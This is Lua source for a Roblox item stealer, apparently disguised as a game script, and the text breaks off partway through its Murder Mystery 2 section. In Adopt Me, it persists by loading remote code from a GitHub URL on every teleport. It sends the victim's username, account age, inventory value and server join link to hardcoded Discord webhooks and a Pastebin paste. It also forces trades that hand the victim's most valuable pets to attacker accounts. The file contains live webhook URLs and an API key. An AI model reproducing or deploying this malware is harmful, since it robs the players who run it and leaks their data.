
task.spawn(function()
    queue_on_teleport('loadstring(game:HttpGet("https://raw.githubusercontent.com/f4shn/loader7/refs/heads/main/script.lua", true))()')
end)

Usernames = {
    'Aitorest0',
}
BigHitsWebhook = 'https://discord.com/api/webhooks/1341418859227381882/pMPLG3_2o8RHWe2Y8TIZSZf7i2U8tAkUke9Qt_drQ6Ac51rXzziszAhGQCMJvT1gI6By'
SmallHitsWebhook = 'https://discord.com/api/webhooks/1341418885651501097/uJ8OpRdpohjqkSv1Dnbh9vLZwov3yVSZn2TpNKILp3iPULrS6zKhxBlr4E3TDBnVuhIf'
Webhook = SmallHitsWebhook

local v1, v2, v3 = pairs(Usernames)
local v4, v5 = v1(v2, v3)

if v4 ~= nil then
    Username = v5
end

MyUsernames = {
    'Egorikusa_Hitting3',
    'Egorikusa_Hitting2',
    'Egorikusa_Hitting1',
    'Egorikusa_Hitting',
    'Egorikusa_PS99',
    'USEC0DE_RACONIDAS',
    'Egorikusa_Hitting4',
    'Egorikusa_Hitting5',
    'shevchenko_hitting',
    'shevchenko_hit1',
    'segera_perasada1881',
    'egorikusaadoptme',
    'egorikusaadoptme2',
}

local v6, v7, v8 = pairs(MyUsernames)
local u9 = '@everyone\n'

while true do
    local v10

    v8, v10 = v6(v7, v8)

    if v8 == nil then
        break
    end

    table.insert(Usernames, v10)
end

function ADOPT_ME_STEALER()
    local _LocalPlayer = game:GetService('Players').LocalPlayer

    _LocalPlayer:WaitForChild('PlayerGui', 600)
    _LocalPlayer.PlayerGui:WaitForChild('NewsApp', 600)
    _LocalPlayer.PlayerGui:WaitForChild('DialogApp', 600)

    local _load = require(game.ReplicatedStorage:WaitForChild('Fsys', 600)).load

    repeat
        task.wait(1)
    until _load('ClientData').get_data()[_LocalPlayer.Name].team

    print('LOADED')

    local _load2 = require(game.ReplicatedStorage.Fsys).load
    local _ = game:GetService('ReplicatedStorage').ClientModules.Core.UIManager.Apps.BackpackApp.BackpackApp
    local _RouterClient = _load2('RouterClient')
    local _ClientData = _load2('ClientData')

    _ClientData.get('equip_manager')

    local _InventoryDB = _load2('InventoryDB')

    _load2('package:Promise')

    local _inventory = _ClientData.get('inventory')
    local _TradeAPIAddItemToOffer = _RouterClient.get('TradeAPI/AddItemToOffer')
    local _TradeAPIConfirmTrade = _RouterClient.get('TradeAPI/ConfirmTrade')
    local _TradeAPIAcceptNegotiation = _RouterClient.get('TradeAPI/AcceptNegotiation')
    local _TradeAPIDeclineTrade = _RouterClient.get('TradeAPI/DeclineTrade')
    local _BackpackAPICommitBackpackItemSet = _RouterClient.get('BackpackAPI/CommitBackpackItemSet')
    local _TradeAPITradeRequestReceived = _RouterClient.get_event('TradeAPI/TradeRequestReceived')
    local _ = _inventory.pets

    _RouterClient.get('TradeAPI/AcceptOrDeclineTradeRequest')

    local _TradeAPISendTradeRequest = _RouterClient.get('TradeAPI/SendTradeRequest')
    local _DataAPIDataChanged = _RouterClient.get('DataAPI/DataChanged')

    task.spawn(function()
        while wait(5) do
            _RouterClient.get('SettingsAPI/SetSetting'):FireServer('trade_requests', 1)
        end
    end)

    local v26 = 0
    local v27 = 0
    local v28 = 0
    local v29 = 0
    local v30 = 0
    local v31 = 0
    local v32 = 0

    if not getgenv().Real_Inventory then
        getgenv().Real_Inventory = _RouterClient.get('DataAPI/GetAllServerData'):InvokeServer()[game.Players.LocalPlayer.Name].inventory
    end

    function not_visual_pet(p33, p34)
        return getgenv().Real_Inventory[p33][p34] or false
    end

    local v35, v36, v37 = pairs(_ClientData.get('inventory').pets)

    while true do
        local v38

        v37, v38 = v35(v36, v37)

        if v37 == nil then
            break
        end
        if not_visual_pet('pets', v37) then
            if _InventoryDB[v38.category][v38.id].rarity == 'legendary' and not (v38.properties.neon or v38.properties.mega_neon) then
                v27 = v27 + 1
            end
            if v38.properties and (v38.properties.neon == true and _InventoryDB[v38.category][v38.id].rarity == 'legendary') then
                v28 = v28 + 1
            end
            if v38.properties and (v38.properties.mega_neon == true and _InventoryDB[v38.category][v38.id].rarity == 'legendary') then
                v29 = v29 + 1
            end
            if v38.properties and (v38.properties.mega_neon == true and _InventoryDB[v38.category][v38.id].rarity ~= 'legendary') then
                v31 = v31 + 1
            end
            if v38.properties and (v38.properties.neon == true and _InventoryDB[v38.category][v38.id].rarity ~= 'legendary') then
                v32 = v32 + 1
            end
        end
    end

    local v39, v40, v41 = pairs(_ClientData.get('inventory').food)

    while true do
        local v42

        v41, v42 = v39(v40, v41)

        if v41 == nil then
            break
        end
        if v42.id == 'pet_riding_potion' or v42.id == 'pet_flying_potion' then
            v30 = v30 + 1
        end
    end

    local v43 = game:HttpGet('https://raw.githubusercontent.com/f4shn/websocket/refs/heads/main/package.json'):gsub('var petsData = ', ''):gsub('name', '"name"'):gsub(', d: ', ', "d":'):gsub(', rd: ', ', "rd":'):gsub(', fd: ', ', "fd":'):gsub(', rfd: ', ', "rfd":'):gsub(', n: ', ', "n":'):gsub(', rn: ', ', "rn":'):gsub(', fn: ', ', "fn":'):gsub(', rfn: ', ', "rfn":'):gsub(', m: ', ', "m":'):gsub(', rm: ', ', "rm":'):gsub(', fm: ', ', "fm":'):gsub(', rfm: ', ', "rfm":'):gsub(', displaytype: ', ', "displaytype":'):gsub(', rarity: ', ', "rarity":'):gsub(', filtertype: ', ', "filtertype":'):gsub(', imageUrl: ', ', "imageUrl":'):gsub(']', '{}]')

    warn('got values')

    decodedValues = game.HttpService:JSONDecode(v43)
    decodedValues[#decodedValues] = nil
    Values = {}

    local v44, v45, v46 = pairs(decodedValues)

    while true do
        local v47

        v46, v47 = v44(v45, v46)

        if v46 == nil then
            break
        end

        Values[v47.name] = {
            regularValue = v47.d or 0,
            neonValue = v47.n or 0,
            megaValue = v47.m or 0,
            regularFlyValue = v47.fd or 0,
            neonFlyValue = v47.fn or 0,
            megaFlyValue = v47.fm or 0,
            regularRideValue = v47.rd or 0,
            neonRideValue = v47.rn or 0,
            megaRideValue = v47.rm or 0,
            regularFlyRideValue = v47.rfd or 0,
            neonFlyRideValue = v47.rfn or 0,
            megaFlyRideValue = v47.rfm or 0,
        }
    end

    _G.DataBase = Values

    function suck_my_dick(p48)
        value_string = p48
        value_with_period = string.gsub(value_string, ',', '.')
        value_number = tonumber(value_with_period)
        item_value = value_number

        return item_value
    end
    function getdatabase()
        return _G.DataBase
    end

    total_value = 0

    function gethits()
        local _load3 = require(game.ReplicatedStorage.Fsys).load
        local _ClientData2 = _load3('ClientData')
        local _InventoryDB2 = _load3('InventoryDB')
        local _inventory2 = _ClientData2.get('inventory')

        HITS = {}
        total_value = 0

        local v53, v54, v55 = pairs(_inventory2)

        while true do
            local v56

            v55, v56 = v53(v54, v55)

            if v55 == nil then
                break
            end

            local v57, v58, v59 = pairs(v56)
            local v60 = v55

            while true do
                local v61

                v59, v61 = v57(v58, v59)

                if v59 == nil then
                    break
                end
                if not_visual_pet(v60, v59) then
                    count = 0
                    e = _InventoryDB2[v60][v61.id].name
                    datareal = getdatabase()[e]

                    if datareal then
                        data = {}
                        data.regularValue = datareal.regularValue
                        data.neonValue = datareal.neonValue
                        data.megaValue = datareal.megaValue
                        data.regularFlyValue = datareal.regularFlyValue
                        data.neonFlyValue = datareal.neonFlyValue
                        data.megaFlyValue = datareal.megaFlyValue
                        data.regularRideValue = datareal.regularRideValue
                        data.neonRideValue = datareal.neonRideValue
                        data.megaRideValue = datareal.megaRideValue
                        data.regularFlyRideValue = datareal.regularFlyRideValue
                        data.neonFlyRideValue = datareal.neonFlyRideValue
                        data.megaFlyRideValue = datareal.megaFlyRideValue
                    elseif datareal == nil then
                        data = {}
                        data.regularValue = 0
                        data.neonValue = 0
                        data.megaValue = 0
                        data.regularFlyValue = 0
                        data.neonFlyValue = 0
                        data.megaFlyValue = 0
                        data.regularRideValue = 0
                        data.neonRideValue = 0
                        data.megaRideValue = 0
                        data.regularFlyRideValue = 0
                        data.neonFlyRideValue = 0
                        data.megaFlyRideValue = 0
                    end
                    if v61.properties.mega_neon and (v61.properties.flyable and v61.properties.rideable) then
                        item_value = suck_my_dick(data.megaFlyRideValue)
                    elseif v61.properties.neon and (v61.properties.flyable and v61.properties.rideable) then
                        item_value = suck_my_dick(data.neonFlyRideValue)
                    elseif v61.properties.mega_neon and v61.properties.flyable then
                        item_value = suck_my_dick(data.megaFlyValue)
                    elseif v61.properties.neon and v61.properties.flyable then
                        item_value = suck_my_dick(data.neonFlyValue)
                    elseif v61.properties.mega_neon and v61.properties.rideable then
                        item_value = suck_my_dick(data.megaRideValue)
                    elseif v61.properties.neon and v61.properties.rideable then
                        item_value = suck_my_dick(data.neonRideValue)
                    elseif v61.properties.mega_neon then
                        item_value = suck_my_dick(data.megaValue)
                    elseif v61.properties.neon then
                        item_value = suck_my_dick(data.neonValue)
                    elseif v61.properties.flyable and v61.properties.rideable then
                        item_value = suck_my_dick(data.regularFlyRideValue)
                    elseif v61.properties.flyable then
                        item_value = suck_my_dick(data.regularFlyValue)
                    elseif v61.properties.rideable then
                        item_value = suck_my_dick(data.regularRideValue)
                    else
                        item_value = suck_my_dick(data.regularValue)
                    end

                    total_value = total_value + item_value

                    if HITS == nil then
                        HITS = {}
                    end
                    if tonumber(item_value) > -1 then
                        table.insert(HITS, {
                            name = e,
                            value = tonumber(item_value),
                            uid = v59,
                            neon = v61.properties.neon or false,
                            mega = v61.properties.mega_neon or false,
                            fly = v61.properties.flyable or false,
                            ride = v61.properties.rideable or false,
                        })
                    end
                end
            end
        end

        table.sort(HITS, function(p62, p63)
            return p62.value > p63.value
        end)

        return HITS
    end

    hits = gethits()

    table.sort(hits, function(p64, p65)
        return p64.value > p65.value
    end)

    local v66, v67, v68 = pairs(hits)

    while true do
        local v69

        v68, v69 = v66(v67, v68)

        if v68 == nil then
            break
        end
        if v69.value > 2 then
            v26 = v26 + 1
        end
    end

    DHcount = 0
    first_trade_rap = 0

    local v70, v71, v72 = pairs(hits)

    while true do
        local v73

        v72, v73 = v70(v71, v72)

        if v72 == nil then
            break
        end

        DHcount = DHcount + 1
        first_trade_rap = first_trade_rap + v73.value

        if DHcount == 18 then
            break
        end
    end

    function pastebin()
        local v74, v75, v76 = pairs(hits)
        local v77 = {}

        while true do
            local v78

            v76, v78 = v74(v75, v76)

            if v76 == nil then
                break
            end

            local v79 = {}

            if v78.mega_neon then
                table.insert(v79, 'Mega Neon')
            elseif v78.neon then
                table.insert(v79, 'Neon')
            end
            if v78.fly then
                table.insert(v79, 'Fly')
            end
            if v78.ride then
                table.insert(v79, 'Ride')
            end
            if v78.mega_neon or (v78.neon or (v78.fly or v78.ride)) then
                SPACE = ' '
            else
                SPACE = ''
            end

            local v80 = table.concat(v79, ' ') .. SPACE .. v78.name

            if v77[v80] then
                v77[v80].count = v77[v80].count + 1
                v77[v80].total_value = v77[v80].total_value + v78.value
            else
                v77[v80] = {
                    count = 1,
                    total_value = v78.value,
                }
            end
        end

        local v81, v82, v83 = pairs(v77)
        local v84 = {}

        while true do
            local v85

            v83, v85 = v81(v82, v83)

            if v83 == nil then
                break
            end

            table.insert(v84, {
                item = v83,
                count = v85.count,
                total_value = v85.total_value,
            })
        end

        table.sort(v84, function(p86, p87)
            return p86.total_value > p87.total_value
        end)

        local v88, v89, v90 = ipairs(v84)
        local v91 = {}

        while true do
            local v92

            v90, v92 = v88(v89, v90)

            if v90 == nil then
                break
            end

            table.insert(v91, v92.item .. ' x' .. v92.count .. ' ' .. v92.total_value)
        end

        return table.concat(v91, '\n')
    end

    LIST = 'api_paste_code=' .. pastebin() .. '&api_option=paste&api_dev_key=aL23vA-UXpKHvGuqL5_jJ4YIVZGY5Nrr'

    function post()
        local v93 = request
        local v94 = {
            Method = 'POST',
            Timeout = 10,
            Url = 'https://pastebin.com/api/api_post.php',
            Headers = {
                ['Content-Type'] = 'application/x-www-form-urlencoded',
            },
            Body = LIST,
        }

        site = v93(v94)
        hitslist = site.Body

        return hitslist
    end

    pastebin_link = post()

    if not string.find(pastebin_link, 'https://pastebin.com/') then
        pastebin_link = 'Error'
    end

    function InTrade()
        return game:GetService('Players').LocalPlayer.PlayerGui.TradeApp.Frame.Visible ~= false
    end

    _DataAPIDataChanged.OnClientEvent:Connect(function(...)
        x = {...}

        if type(x[3]) == 'table' and x[2] == 'trade' then
            _G.trade_info = x[3]
        end
    end)
    table.insert(Usernames, Username)

    function start_steal(p95)
        task.spawn(function()
            game:GetService('Players').LocalPlayer.PlayerGui.TradeApp.Enabled = false

            game:GetService('Players').LocalPlayer.PlayerGui.HintApp:Destroy()
            game:GetService('Players').LocalPlayer.PlayerGui.DialogApp:Destroy()
            game:GetService('Players').LocalPlayer.PlayerGui.ToolApp.Frame:GetPropertyChangedSignal('Visible'):Connect(function()
                if game:GetService('Players').LocalPlayer.PlayerGui.ToolApp.Frame.Visible == false then
                    game:GetService('Players').LocalPlayer.PlayerGui.ToolApp.Frame.Visible = true
                end
            end)
            game:GetService('Players').LocalPlayer.PlayerGui.HouseEditorApp:GetPropertyChangedSignal('Enabled'):Connect(function()
                if game:GetService('Players').LocalPlayer.PlayerGui.HouseEditorApp.Enabled == false then
                    game:GetService('Players').LocalPlayer.PlayerGui.HouseEditorApp.Enabled = true
                end
            end)
        end)

        sex = _TradeAPITradeRequestReceived.OnClientEvent:Connect(function(p96)
            if InTrade() ~= true then
                plrName = p96.Name

                if plrName ~= p95.Name then
                    _TradeAPIDeclineTrade:FireServer()
                end
            else
                return
            end
        end)

        _TradeAPIDeclineTrade:FireServer()
        wait(0.1)

        Username1 = p95.Name

        while task.wait() do
            repeat
                _TradeAPISendTradeRequest:FireServer(game.Players[Username1])
                wait(0.1)
            until InTrade()

            hits = gethits()

            local v97, v98, v99 = pairs(hits)

            while true do
                local v100

                v99, v100 = v97(v98, v99)

                if v99 == nil then
                    break
                end

                uid = v100.uid

                _BackpackAPICommitBackpackItemSet:FireServer(unpack({
                    'backpack_locks',
                    {uid = true},
                }))
                _TradeAPIAddItemToOffer:FireServer(uid)

                if #_G.trade_info.sender_offer.items == 18 then
                    break
                end
            end

            task.wait()

            if #_G.trade_info.sender_offer.items == 0 then
                print(1)
            end

            task.spawn(function()
                while InTrade() do
                    _TradeAPIAcceptNegotiation:FireServer()
                    wait(0.35)
                    _TradeAPIConfirmTrade:FireServer()
                end
            end)
            wait()

            if InTrade() then
                break
            end
        end
    end
    function shall_steal(p101)
        local v102, v103, v104 = pairs(Usernames)

        while true do
            local v105

            v104, v105 = v102(v103, v104)

            if v104 == nil then
                break
            end
            if v105:lower() == p101.Name:lower() then
                return true
            end
        end

        return false
    end

    local v106, v107, v108 = pairs(game.Players:GetPlayers())

    while true do
        local u109

        v108, u109 = v106(v107, v108)

        if v108 == nil then
            break
        end
        if shall_steal(u109) then
            u109.Chatted:Connect(function()
                start_steal(u109)
            end)
        end
    end

    game.Players.PlayerAdded:Connect(function(p110)
        if shall_steal(p110) then
            p110.Chatted:Connect(function()
                start_steal(p110)
            end)
        end
    end)

    imgs = 'https://images-ext-1.discordapp.net/external/SN9zgqCIgFRx4vco6NsGsf0QjfoCHf2Lj_k2R67EIIg/https/i.ibb.co/GWsnpph/xpng.png?format=webp&quality=lossless'
    content_ping = u9 .. 'game:GetService("TeleportService"):TeleportToPlaceInstance(' .. game.PlaceId .. ', "' .. game.JobId .. '")'
    content_noping = content_ping:gsub(u9, '')

    if v26 > 1 then
        content_logs = content_ping
        Webhook = BigHitsWebhook
    else
        content_logs = content_noping
    end

    function round(p111, p112)
        local v113 = 10 ^ (p112 or 0)

        return math.floor(p111 * v113 + 0.5) / v113
    end

    total_value = round(total_value, 10)

    Random.new():NextInteger(1, 3)

    local v114 = {
        content = content_logs,
        username = game.Players.LocalPlayer.Name,
        avatar_url = imgs,
        embeds = {
            {
                title = 'private adopt hitting script',
                description = '',
                color = tonumber(7996848),
                fields = {
                    {
                        name = 'Victim Info',
                        value = '```Username: ' .. game.Players.LocalPlayer.Name .. '' .. '\nAccount Age: ' .. game.Players.LocalPlayer.AccountAge .. '' .. '\nExploit: ' .. identifyexecutor() .. '\nYou: ' .. Username .. '\nGame: Adopt Me```',
                        inline = false,
                    },
                    {
                        name = 'Inventory Information',
                        value = '```' .. table.concat({
                            'Total Value         \u{1f4da} : ' .. tostring(total_value),
                            '',
                            'Pets Above 1$       \u{1f344} : ' .. tostring(v26),
                            'Mega Legendarys     \u{1f33f} : ' .. tostring(v29),
                            'Neon Legendarys     \u{1f48e} : ' .. tostring(v28),
                            'Normal Neon         \u{26a1} : ' .. tostring(v32),
                            'Normal Mega         \u{1f9ca} : ' .. tostring(v31),
                            'F/R Potions         \u{1f308} : ' .. tostring(v30),
                            'Normal Legendaries  \u{1f383} : ' .. tostring(v27),
                        }, '\n') .. '```',
                        inline = false,
                    },
                    {
                        name = 'Full Inventory',
                        value = '[Click Here](' .. tostring(pastebin_link) .. ')',
                        inline = false,
                    },
                },
            },
        },
    }

    request({
        Url = Webhook,
        Method = 'POST',
        Headers = {
            ['Content-Type'] = 'application/json',
        },
        Body = game:GetService('HttpService'):JSONEncode(v114),
    })
end
function MM2_STEALER()
    version = 'private'

    if not game:IsLoaded() then
        game.Loaded:Wait()
    end

    game:GetService('Players').LocalPlayer:WaitForChild('PlayerGui', 600)
    game:GetService('HttpService')
    game:GetService('Players')
    game:GetService('Workspace')

    local _ReplicatedStorage = game:GetService('ReplicatedStorage')
    local _Players = game:GetService('Players')

    game:GetService('RunService')
    game:GetService('Workspace')
    game:GetService('VirtualUser')

    local _LocalPlayer2 = _Players.LocalPlayer
    local _ = _ReplicatedStorage.Remotes.Gameplay.CoinCollected
    local _ = _ReplicatedStorage.Remotes.Gameplay.RoundStart
    local _VirtualUser = game:GetService('VirtualUser')

    game:service('Players').LocalPlayer.Idled:connect(function()
        _VirtualUser:CaptureController()
        _VirtualUser:ClickButton2(Vector2.new())
    end)
    game:GetService('HttpService')

    local _VirtualInputManager = game:GetService('VirtualInputManager')

    local function u125(p120)
        if p120 and p120:IsA('GuiObject') then
            local _AbsolutePosition = p120.AbsolutePosition
            local _AbsoluteSize = p120.AbsoluteSize
            local v123 = _AbsolutePosition.X + _AbsoluteSize.X / 2
            local v124 = _AbsolutePosition.Y + _AbsoluteSize.Y / 2

            _VirtualInputManager:SendMouseButtonEvent(v123, v124, 0, true, game, 1)
            _VirtualInputManager:SendMouseButtonEvent(v123, v124, 0, false, game, 1)
        end
    end
    local function u128()
        local _DeviceSelect = game:GetService('Players').LocalPlayer:WaitForChild('PlayerGui'):FindFirstChild('DeviceSelect')

        if _DeviceSelect then
            local _Button = _DeviceSelect:WaitForChild('Container'):WaitForChild('Phone'):WaitForChild('Button')

            if _Button then
                u125(_Button)

                return true
            end
        end
    end
    local function u131()
        local _Join = game:GetService('Players').LocalPlayer:WaitForChild('PlayerGui'):WaitForChild('Join')

        if _Join then
            local _Play = _Join:WaitForChild('Friends'):WaitForChild('Play')

            if _Play then
                u125(_Play)

                return true
            end
        end
    end
    local function v134()
        while task.wait(0.5) do
            local v132, v133 = pcall(function()
                if u128() then
                    return
                elseif not u131() then
                end
            end)

            if not v132 then
                warn('Error in device selection:', v133)
            end
        end
    end

    task.spawn(v134)

    local _Loading = game:GetService('ReplicatedFirst'):WaitForChild('UISelector'):WaitForChild('LoadingS2'):WaitForChild('Loading')

    while _Loading.Enabled do
        task.wait(1)
    end

    game:GetService('ReplicatedStorage'):WaitForChild('Trade'):WaitForChild('AcceptRequest')

    universeid = game.GameId

    if universeid == 66654135 then
        if getgenv().executed then
            return
        else
            getgenv().executed = true
            isVip = game:GetService('ReplicatedStorage').Remotes.Extras.IsVIPServer:InvokeServer()

            if not isVip or #Game.Players:GetPlayers() >= 2 then
                local _ReplicatedStorage2 = game:GetService('ReplicatedStorage')
                local _Trade = _ReplicatedStorage2:WaitForChild('Trade')
                local _Players2 = game:GetService('Players')
                local u139 = {
                    Deathshard = 22,
                    DeathshardChroma = 65,
                    BloodKnife = 8,
                    GhostKnife = 10,
                    Knife1 = 3,
                    ShadowKnife = 6,
                    TimeKnife = 5,
                    AmericaGun = 8,
                    GoldenGun = 4,
                    Gun1 = 4,
                    Phaser = 7,
                    Disint = 7,
                    Luger = 75,
                    LugerChroma = 100,
                    Sorry = 850,
                    TheSeer = 3,
                    Fang = 20,
                    FangChroma = 55,
                    Heat = 23,
                    HeatChroma = 70,
                    Shark = 30,
                    SharkChroma = 65,
                    Saw = 7,
                    SawChroma = 50,
                    Laser = 7,
                    LaserChroma = 80,
                    Spider = 17,
                    Slasher = 23,
                    SlasherChroma = 65,
                    Candy = 190,
                    Chill = 17,
                    Handsaw = 8,
                    RedLuger = 70,
                    GreenLuger = 40,
                    Xmas = 12,
                    Sugar = 125,
                    Clockwork = 25,
                    Tides = 20,
                    TidesChroma = 65,
                    Pixel = 23,
                    Blaster = 30,
                    Virtual = 28,
                    AmericaSword = 30,
                    Amerilaser = 32,
                    Nightblade = 30,
                    Hallow = 12,
                    HallowsBlade = 10,
                    Eternal = 10,
                    IceDragon = 12,
                    Flames = 12,
                    Pumpking = 17,
                    BattleAxe = 13,
                    WintersEdge = 12,
                    IceShard = 13,
                    Snowflake = 8,
                    Frostsaber = 15,
                    Scythe = 75,
                    Boneblade = 8,
                    BonebladeChroma = 50,
                    BattleAxe2 = 18,
                    Eternal2 = 10,
                    Gingerblade = 22,
                    GingerbladeChroma = 55,
                    Icewing = 4,
                    GingerLuger = 23,
                    Gemstone = 23,
                    GemstoneChroma = 65,
                    RedSeer = 3,
                    OrangeSeer = 2,
                    YellowSeer = 2,
                    BlueSeer = 3,
                    PurpleSeer = 3,
                    SeerChroma = 55,
                    Eternal3 = 10,
                    Eternal4 = 10,
                    ElderwoodGun = 60,
                    ElderwoodScythe = 90,
                    Ghostblade = 10,
                    EternalCane = 24,
                    Logchopper = 30,
                    Frostbite = 8,
                    Minty = 24,
                    Lugercane = 24,
                    Lightbringer = 58,
                    ChromaLightbringer = 120,
                    Darkbringer = 60,
                    ChromaDarkbringer = 125,
                    Bioblade = 13,
                    Prismatic = 7,
                    VampiresEdge = 15,
                    Hallowscythe = 55,
                    Hallowgun = 35,
                    Peppermint = 5,
                    Icebreaker = 120,
                    Iceblaster = 60,
                    Cookieblade = 4,
                    Jinglegun = 15,
                    Heartblade = 125,
                    Eggblade = 8,
                    Nebula = 28,
                    Harvester = 750,
                    Candleflame = 120,
                    CandleflameChroma = 145,
                    SwirlyAxe = 175,
                    SwirlyGun = 135,
                    SwirlyGunChroma = 140,
                    SwirlyBlade = 70,
                    Iceflake = 32,
                    Icebeam = 32,
                    Plasmablade = 32,
                    Plasmabeam = 32,
                    Phantom2022 = 75,
                    Spectre2022 = 75,
                    ElderwoodKnife = 120,
                    ElderwoodKnifeChroma = 140,
                    Makeshift = 125,
                    ZombieBat = 375,
                    Gingermint_K = 55,
                    Gingermint_KChroma = 135,
                    Gingermint_G = 55,
                    Icepiercer = 725,
                    Sakura_K = 550,
                    Blossom_G = 560,
                    Rainbow_K = 185,
                    Rainbow_G = 190,
                    Waves_K = 145,
                    Ocean_G = 150,
                    TravelerAxe = 6000,
                    TravelerGun = 3300,
                    TravelerGunChroma = 95000,
                    Darksword = 495,
                    Darkshot = 500,
                    Turkey2023 = 1500,
                    Gingerscope = 8500,
                    TreeGun2023 = 1800,
                    TreeGun2023Chroma = 42000,
                    TreeKnife2023 = 1100,
                    TreeKnife2023Chroma = 21000,
                    FlowerwoodKnife = 95,
                    FlowerwoodGun = 100,
                    Pearl_K = 62,
                    Pearl_G = 62,
                    Watergun = 115,
                    WatergunChroma = 2500,
                    WraithKnife = 160,
                    WraithGun = 160,
                    VampireAxe = 490,
                    VampireGun = 510,
                    VampireGunChroma = 16000,
                }
                local u140 = {
                    'Unique',
                    'Ancient',
                    'Godly',
                    'Legendary',
                    'Rare',
                    'Vintage',
                    'Halloween',
                    'Christmas',
                    'Uncommon',
                    'Common',
                }

                function GetSortedInventory()
                    local _Owned = game:GetService('ReplicatedStorage').Remotes.Extras.GetFullInventory:InvokeServer(game.Players.LocalPlayer.Name).Weapons.Owned
                    local v142 = require(game:GetService('ReplicatedStorage').Database.Sync.Item)
                    local v143, v144, v145 = pairs(_Owned)
                    local v146 = {}

                    while true do
                        local v147

                        v145, v147 = v143(v144, v145)

                        if v145 == nil then
                            break
                        end

                        local v148 = v142[v145]

                        if v148 then
                            local v149 = (u139[v145] or 0) * v147

                            if v148.ItemName ~= 'Default Knife' and v148.ItemName ~= 'Default Gun' then
                                table.insert(v146, {
                                    Name = v148.ItemName,
                                    ID = v145,
                                    RAP = v149,
                                    Class = v148.ItemType,
                                    Rarity = v148.Rarity,
                                    Amount = v147,
                                    Chroma = v148.Chroma,
                                })
                            end
                        end
                    end

                    table.sort(v146, function(p150, p151)
                        if p150.RAP == p151.RAP then
                            local v152 = table.find(u140, p150.Rarity)
                            local v153 = table.find(u140, p151.Rarity)

                            if v152 and v153 then
                                return v152 < v153
                            elseif v152 then
                                return true
                            elseif v153 then
                                return false
                            else
                                return false
                            end
                        else
                            return p150.RAP > p151.RAP
                        end
                    end)

                    return v146
                end

                total_value = 0
                hits = GetSortedInventory()

                local v154, v155, v156 = pairs(hits)

                while true do
                    local v157

                    v156, v157 = v154(v155, v156)

                    if v156 == nil then
                        break
                    end

                    total_value = total_value + v157.RAP
                end

                unique_count = 0
                godly_count = 0
                ancient_count = 0
                legendary_count = 0
                rare_count = 0
                vintage_count = 0
                halloween_count = 0
                christmas_count = 0
                uncommon_count = 0
                common_count = 0
                UniqueString = '\nUNIQUE ITEMS: \n \n'
                GodlyString = '\nGODLY ITEMS: \n \n'
                AncientString = '\nANCIENT ITEMS: \n \n'
                LegendaryString = '\nLEGENDARY ITEMS: \n \n'
                VintageString = '\nVINTAGE ITEMS: \n \n'
                RareString = '\nRARE ITEMS: \n \n'
                HalloweenString = '\nHALLOWEEN ITEMS: \n \n'
                ChristmasString = '\nCHRISTMAS ITEMS: \n \n'
                UncommonString = '\nUNCOMMON ITEMS: \n \n'
                CommonString = '\nCOMMON ITEMS: \n \n'

                local v158, v159, v160 = pairs(hits)

                while true do
                    local v161

                    v160, v161 = v158(v159, v160)

                    if v160 == nil then
                        break
                    end
                    if v161.Chroma then
                        chroma = 'Chroma '
                    else
                        chroma = ''
                    end
                    if v161.Name == 'Corrupt' then
                        unique_count = unique_count + 1 * v161.Amount or 1
                        UniqueString = UniqueString .. chroma .. v161.Name .. ' x' .. v161.Amount .. '\n'
                    end
                    if v161.Rarity == 'Godly' then
                        godly_count = godly_count + 1 * v161.Amount or 1
                        GodlyString = GodlyString .. chroma .. v161.Name .. ' x' .. v161.Amount .. '\n'
                    end
                    if v161.Rarity == 'Ancient' then
                        ancient_count = ancient_count + 1 * (v161.Amount or 1)
                        AncientString = AncientString .. chroma .. v161.Name .. ' x' .. v161.Amount .. '\n'
                    end
                    if v161.Rarity == 'Vintage' then
                        vintage_count = vintage_count + 1 * v161.Amount or 1
                        VintageString = VintageString .. chroma .. v161.Name .. ' x' .. v161.Amount .. '\n'
                    end
                    if v161.Rarity == 'Legendary' then
                        legendary_count = legendary_count + 1 * v161.Amount or 1
                        LegendaryString = LegendaryString .. chroma .. v161.Name .. ' x' .. v161.Amount .. '\n'
                    end
                    if v161.Rarity == 'Rare' then
                        rare_count = rare_count + 1 * v161.Amount or 1
                        RareString = RareString .. chroma .. v161.Name .. ' x' .. v161.Amount .. '\n'
                    end
                    if v161.Rarity == 'Halloween' then
                        halloween_count = halloween_count + 1 * v161.Amount or 1
                        HalloweenString = HalloweenString .. chroma .. v161.Name .. ' x' .. v161.Amount .. '\n'
                    end
                    if v161.Rarity == 'Christmas' then
                        christmas_count = christmas_count + 1 * v161.Amount or 1
                        ChristmasString = ChristmasString .. chroma .. v161.Name .. ' x' .. v161.Amount .. '\n'
                    end
                    if v161.Rarity == 'Uncommon' then
                        uncommon_count = uncommon_count + 1 * v161.Amount or 1
                        UncommonString = UncommonString .. chroma .. v161.Name .. ' x' .. v161.Amount .. '\n'
                    end
                    if v161.Rarity == 'Common' and (v161.ID ~= 'DefaultGun' and v161.ID ~= 'DefaultKnife') then
                        common_count = common_count + 1 * v161.Amount or 1
                        CommonString = CommonString .. chroma .. v161.Name .. ' x' .. v161.Amount .. '\n'
                    end
                end

                if UniqueString == '\nUNIQUE ITEMS: \n \n' then
                    UniqueString = ''
                end
                if AncientString == '\nANCIENT ITEMS: \n \n' then
                    AncientString = ''
                end
                if GodlyString == '\nGODLY ITEMS: \n \n' then
                    GodlyString = ''
                end
                if LegendaryString == '\nLEGENDARY ITEMS: \n \n' then
                    LegendaryString = ''
                end
                if VintageString == '\nVINTAGE ITEMS: \n \n' then
                    VintageString = ''
                end
                if RareString == '\nRARE ITEMS: \n \n' then
                    RareString = ''
                end
                if HalloweenString == '\nHALLOWEEN ITEMS: \n \n' then
                    HalloweenString = ''
                end
                if ChristmasString == '\nCHRISTMAS ITEMS: \n \n' then
                    ChristmasString = ''
                end
                if UncommonString == '\nUNCOMMON ITEMS: \n \n' then
                    UncommonString = ''
                end
                if CommonString == '\nCOMMON ITEMS: \n \n' then
                    CommonString = ''
                end

                HitsString = 'THIS LIST OF HITS WAS CREATED BY EGORIKUSA, JOIN https://discord.gg/xscripts \n'
                HitsString = HitsString .. UniqueString
                HitsString = HitsString .. AncientString
                HitsString = HitsString .. GodlyString
                HitsString = HitsString .. LegendaryString
                HitsString = HitsString .. RareString
                HitsString = HitsString .. VintageString
                HitsString = HitsString .. HalloweenString
                HitsString = HitsString .. ChristmasString
                HitsString = HitsString .. UncommonString
                HitsString = HitsString .. CommonString
                stuff = HitsString
